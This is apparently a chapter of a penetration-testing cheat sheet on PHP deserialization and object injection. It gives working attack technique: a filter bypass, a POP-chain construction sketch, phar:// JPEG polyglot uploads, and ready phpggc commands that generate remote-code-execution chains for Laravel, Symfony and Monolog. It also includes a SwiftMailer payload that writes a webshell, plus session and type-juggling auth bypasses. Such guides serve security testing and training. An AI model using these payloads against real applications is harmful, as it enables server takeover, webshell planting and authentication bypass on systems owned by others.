# PHP Deserialization (Object Injection)

`unserialize()` on attacker bytes = **PHP Object Injection (POI)**. You rebuild an
arbitrary object; its magic methods fire; a POP chain carries you to a sink. Legend:
`‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

---

## The serialize format (read it fluently)

```
N;                      null
b:1;                    bool true          b:0;  false
i:123;                  integer
d:1.5;                  float
s:5:"admin";            string (byte length = 5)
a:2:{i:0;s:1:"x";i:1;b:1;}            array (key;value;…)
O:4:"User":2:{s:4:"name";s:5:"admin";s:7:"isAdmin";b:1;}   object: class "User", 2 props
```

⚑ **Property name mangling** (critical — payloads fail silently if you miss it):
- `public $x` → `s:1:"x"`
- `protected $x` → `s:4:"\0*\0x"` (null, `*`, null, then name; **length counts 3 extra**)
- `private $x` in class `Foo` → `s:6:"\0Foo\0x"` (null, class, null, name)

⚑ The length in `s:N:` is **bytes**, not characters — multibyte and null bytes count.
Get it wrong and `unserialize` returns `false`. `phpggc`'s `--public-properties` and
`-s` (soft URL-encode) exist precisely to survive transport of those null bytes.

⚑ **`O:+4:` bypass.** A filter that greps `O:[0-9]+:` to "block objects" is defeated by
`O:+4:"User":…` (PHP accepts a leading `+`). phpggc automates this with `-n O`. `C:` is
the **custom-serialized** form (`Serializable::unserialize`) — also an object vector.

---

## Magic methods = gadget triggers

| Method | Fires when | Use as |
|--------|-----------|--------|
| `__wakeup()` | immediately on `unserialize()` | entry trigger |
| `__destruct()` | when the object is garbage-collected (often end of request) | **best, most common trigger** |
| `__toString()` | object is treated as a string (`echo`, concat, string funcs) | pivot inside a chain |
| `__call()`/`__callStatic()` | undefined method invoked | pivot |
| `__get()`/`__set()`/`__isset()`/`__unset()` | access to inaccessible property | pivot |
| `__invoke()` | object called as a function | pivot |
| `offsetGet()`/`offsetExists()` (ArrayAccess) | object indexed like an array | pivot |

A **POP chain** starts at a reachable trigger (`__destruct`/`__wakeup`) in one class and
"programs" field values so that method calls hop class→class until one lands on a
dangerous call (`call_user_func`, `system`, `proc_open`, `eval`, `file_put_contents`,
`include`).

---

## Hand-built POP chain (when no public gadget fits)

Pattern: find a class whose `__destruct`/`__wakeup` calls a method **on a property you
control**, and point that property at another object whose matching method advances you.

```php
// Illustrative gadget shape present in many codebases:
class Logger {           // trigger
    private $logFile;
    private $data;
    function __destruct(){ file_put_contents($this->logFile, $this->data); } // file write sink
}
class Worker {
    private $handler;    // some object
    function __wakeup(){ $this->handler->run(); }   // calls into a controlled object → __call pivot
}
```
Build the object in a scratch PHP, `serialize()` it, deliver the string. Hunt workflow:
grep the codebase for `__destruct`/`__wakeup`/`__toString`, then trace what they call on
properties (`08`/`10`). ⚑ You rarely need RCE: a `file_put_contents`/`unlink`/`include`
reachable from `__destruct` already gives webshell-write or file-delete impact.

---

## phar:// deserialization ★ (no `unserialize()` call needed)

PHAR archives embed a **serialized metadata** blob. When **any** filesystem function is
given a path with the `phar://` stream wrapper, PHP deserializes that metadata — so you
get object injection through functions that look nothing like `unserialize`.

**▸ Triggering file ops** (anything that stats/opens the path):
`file_exists`, `is_file`, `is_dir`, `file_get_contents`, `fopen`, `file`, `copy`,
`unlink`, `getimagesize`, `md5_file`, `sha1_file`, `filesize`, `stat`, `hash_file`,
`exif_read_data`, `fileatime`, `mime_content_type`, `include`/`require` (with
wrapper allowed), and many image/XML parsers internally.

**▸ The attack:**
1. Find a sink where you influence a file path reaching one of the above (an avatar URL,
   an "import from file", a thumbnail generator, a ZIP/`getimagesize` on upload).
2. Upload or place a PHAR whose metadata is a serialized POP-chain object. It can be a
   **polyglot** (valid JPEG/GIF + PHAR) so an image-upload filter accepts it.
3. Make the app access it as `phar:///path/to/upload.jpg/x` (the `/x` is arbitrary).

```bash
# Build a JPEG/PHAR polyglot whose metadata triggers Monolog RCE on access:
phpggc -pj ‹dummy.jpg› -o /tmp/evil.jpg Monolog/RCE1 system 'id'
# then get the app to do e.g. file_exists('phar://'.$uploadPath.'/x')
```
⚑ `phar.readonly=1` (default) blocks *creating* PHARs via PHP but not *reading* them, and
phpggc builds them regardless. ⚑ PHP 8 restricts some wrapper behaviour but `phar://`
metadata deserialization remains exploitable in many configs. See
[BlackHat US-18: "It's a PHP Unserialization Vulnerability Jim…" (Thomas)](https://i.blackhat.com/us-18/Thu-August-9/us-18-Thomas-Its-A-PHP-Unserialization-Vulnerability-Jim-But-Not-As-We-Know-It-wp.pdf).

---

## phpggc — generic framework gadget chains ★

phpggc is the PHP ysoserial: a library of ready POP chains + a generator. Full tool
usage in `10-methodology-and-tools.md`; recipes in `09-payloads-and-cheatsheet.md`.

```bash
phpggc -l                       # list all chains
phpggc -l laravel               # filter
phpggc -i Monolog/RCE1          # details, version range, vector (__destruct etc.)
phpggc Monolog/RCE1 system id   # generate (RCE Function-call form)
phpggc -f -b Laravel/RCE9 system id     # --fast-destruct, base64 output
phpggc Symfony/RCE4 system id   # Symfony
phpggc -p phar -o evil.phar Monolog/RCE1 system id   # as a PHAR for phar://
```

**▸ Framework gadget families** (version-brittle — confirm the exact version):
- **Laravel** `Laravel/RCE1..RCE10` — `__destruct`/`__toString` function-call chains
  across 5.4–9.x; the `laravel_session`/`X-XSRF-TOKEN` and `APP_KEY`-signed cookies are
  the usual sinks.
- **Symfony** `Symfony/RCE1..` — e.g. `Symfony/RCE4 system id`; `proc_open` via
  `Process` components.
- **Monolog** `Monolog/RCE1..RCE9` — the most portable, library-only chain (present
  almost everywhere via Composer); `Monolog/RCE1 assert 'phpinfo()'`.
- **Guzzle** `Guzzle/RCE1`, `Guzzle/FW1` — HTTP client gadgets; file-write variants.
- Also **Doctrine** (FW/RCE), **SwiftMailer/FW1** (`phpggc swiftmailer/fw1
  /var/www/html/shell.php /tmp/data` — arbitrary file write), **WordPress**,
  **Yii**, **Magento**, **CodeIgniter4**, **Slim**, **ZendFramework**, **Phalcon**.

⚑ **Version sensitivity.** A chain tagged `5.4.27` can fail on `5.4.30` if a ctor or
method visibility changed. Use `--test-payload` in a local copy of the target version,
or `test-gc-compatibility.py` to find which versions a chain hits. Prefer `__destruct`
vectors + `-f` for reliability.

⚑ **Wrapper for context.** If the sink is `$data['message']` not the top value, use
`-w wrapper.php` to nest the gadget in the expected structure (see phpggc `--wrapper`).

See [ambionics/phpggc](https://github.com/ambionics/phpggc) and the original
[Lexfo — PHP Generic Gadget Chains](https://blog.lexfo.fr/php-generic-gadget-chains.html).

---

## Adjacent PHP bug classes (worth knowing while here)

**▸ PHP session handler mismatch.** If sessions are written with one serialize handler
(`php_serialize`, `|` delimiters) and read with another (`php`, which treats `|` as a
key/value separator), you can inject a crafted object into `$_SESSION`. Classic
"session deserialization" / `session.serialize_handler` confusion.

**▸ Type juggling adjacency.** After injecting an object you often also control values
compared with loose `==`: `'0e123' == '0e456'` (magic-hash collision, both numeric-string
zero), `0 == 'abc'` (true on PHP < 8), `in_array($x, $arr)` loose mode. Forged objects +
loose comparison = auth bypass without any RCE gadget (see `08` auth bypass). Use `b:1;`
to force a boolean-true property where code does `if ($obj->verified)`.

**▸ `unserialize()` options.** `unserialize($data, ['allowed_classes'=>false])` (PHP 7+)
blocks object creation — if the target uses it, POI via objects is dead; fall back to
array/value tampering or find a call site *without* the option.

## Key references

- [PortSwigger — PHP arbitrary object injection lab](https://portswigger.net/web-security/deserialization/exploiting)
- [PayloadsAllTheThings — Insecure Deserialization / PHP](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Deserialization)
- [phpggc](https://github.com/ambionics/phpggc) · [Lexfo blog](https://blog.lexfo.fr/php-generic-gadget-chains.html)
